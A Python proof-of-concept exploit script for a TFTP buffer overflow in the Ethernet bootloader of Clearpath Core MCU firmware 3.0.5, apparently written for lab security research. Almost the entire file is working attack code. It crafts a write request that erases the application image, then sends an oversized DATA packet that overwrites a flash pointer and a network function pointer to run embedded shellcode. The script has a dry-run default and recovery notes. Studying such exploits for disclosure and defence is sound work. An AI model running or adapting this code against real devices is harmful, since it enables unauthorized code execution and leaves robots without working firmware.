#!/usr/bin/env python3
"""Clearpath Core MCU firmware 3.0.5 -- Ethernet bootloader TFTP out-of-bounds write.

Laboratory proof of concept.  Two UDP datagrams are sent to the MCU's bootloader:

  1. a TFTP WRQ, which opens a transfer session and (by firmware design) erases the
     application region 0x08010000-0x080FFFFF;
  2. a TFTP DATA block whose 608-byte payload overflows the bootloader's 512-byte DATA
     buffer at 0x20000478.  The overflow rewrites

        0x20000680  flash write pointer      -> attacker-chosen flash address
        0x2000069C  struct netif             -> netif->linkoutput = shellcode address

     The bootloader then programs flash at the attacker address and dispatches the DATA
     ACK through the corrupted netif, executing the Thumb stub that the overflow placed
     at 0x20000578.

Because the TFTP WRQ is a firmware-update request, running this against real hardware
removes the installed application image; the device stays in its bootloader until the
vendor image is written back through the same TFTP interface.  Use a laboratory unit and
read RECOVERY below.

RECOVERY (after the test): put the MCU in its bootloader (power cycle; the bootloader stays
resident) and flash the vendor image with the official tool:
    ros2 run clearpath_firmware flash            # or: clearpath_firmware/ethernet_flash.py
using the matching `core_application.bin` from ros-jazzy-clearpath-firmware 3.0.5.

If `--arm` is not given the script only prints the frames (dry run).
"""
import argparse
import socket
import struct
import sys
import time

TFTP_PORT = 69
COPY_DEST = 0x20000478          # bootloader BSS DATA buffer
FLASH_TARGET = 0x080E0000       # erased, unused app-region flash: non-destructive target
SHELLCODE = bytes([
    0x42, 0x20,                 # movs r0, #0x42
    0x01, 0x49,                 # ldr  r1, [pc, #4]   -> literal at +8
    0x08, 0x60,                 # str  r0, [r1]
    0xFE, 0xE7,                 # b    .
]) + struct.pack('<I', 0x2000F000)
SHELLCODE_OFF = 0x100           # -> 0x20000578
NETIF_OFF = 0x224               # 0x2000069C
FLASH_PTR_OFF = 0x208           # 0x20000680


def netif_bytes(linkoutput):
    """struct netif as built by ethernetif_init(), with linkoutput replaced."""
    mac = bytes([0x00, 0x11, 0x22, 0x33, 0x44, 0x55])
    return (struct.pack('<IIII', 0, 0x0283A8C0, 0x00FFFFFF, 0x0183A8C0)  # next/ip/mask/gw
            + struct.pack('<III', 0x08003B21, 0x08006A75, linkoutput)    # input/output/linkoutput
            + struct.pack('<II', 0, 0)                                   # callbacks
            + struct.pack('<H', 1500) + mac + bytes([6, 0x0A]) + b'st')  # mtu/mac/len/flags/name


def build_wrq(filename=b'firmware'):
    return struct.pack('!H', 2) + filename + b'\x00octet\x00'


def build_data(block=1, length=608, flash_target=FLASH_TARGET, shell_off=SHELLCODE_OFF):
    body = bytearray(length - 4)
    body[shell_off:shell_off + len(SHELLCODE)] = SHELLCODE
    body[FLASH_PTR_OFF:FLASH_PTR_OFF + 4] = struct.pack('<I', flash_target)
    sb = COPY_DEST + shell_off
    blob = netif_bytes(sb | 1)
    body[NETIF_OFF:NETIF_OFF + len(blob)] = blob
    return struct.pack('!HH', 3, block) + bytes(body)


def show(label, pkt):
    print('%s: %d bytes' % (label, len(pkt)))
    print('  ' + pkt[:32].hex(' '), '...' if len(pkt) > 32 else '')
    print('  ' + pkt[-32:].hex(' '))


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument('--target', help='MCU IPv4 address, normally 192.168.131.2')
    ap.add_argument('--source-port', type=int, default=0,
                    help='local UDP port (0 = ephemeral)')
    ap.add_argument('--arm', action='store_true',
                    help='actually transmit (the test erases the application image)')
    ap.add_argument('--flash-target', type=lambda s: int(s, 0), default=FLASH_TARGET,
                    help='flash address the corrupted pointer will use')
    ap.add_argument('--timeout', type=float, default=3.0)
    args = ap.parse_args()

    wrq = build_wrq()
    data = build_data(flash_target=args.flash_target)
    show('WRQ', wrq)
    show('DATA (608-byte payload, overflow at copy offset 520/548)', data)

    if not args.arm:
        print('\ndry run: re-run with --arm --target <mcu-ip> to transmit.')
        return 0
    if not args.target:
        ap.error('--target is required with --arm')

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind(('0.0.0.0', args.source_port))
    sock.settimeout(args.timeout)

    print('\n[1] WRQ -> %s:%d' % (args.target, TFTP_PORT))
    sock.sendto(wrq, (args.target, TFTP_PORT))
    try:
        resp, peer = sock.recvfrom(2048)
        print('    response %s from %s:%d' % (resp.hex(), peer[0], peer[1]))
        if len(resp) < 4 or struct.unpack('!H', resp[:2])[0] != 4:
            print('    unexpected reply; aborting')
            return 2
        server_port = peer[1]
    except socket.timeout:
        print('    no ACK: the device is not in its Ethernet bootloader')
        return 2

    print('[2] DATA block 1 -> %s:%d' % (args.target, server_port))
    sock.sendto(data, (args.target, server_port))
    try:
        resp, peer = sock.recvfrom(2048)
        print('    ACK received: %s (the overwritten linkoutput was not taken)' % resp.hex())
    except socket.timeout:
        print('    no ACK within %.1fs: the bootloader stopped after the overflow '
              '(expected for a successful hijack)' % args.timeout)
    return 0


if __name__ == '__main__':
    sys.exit(main())
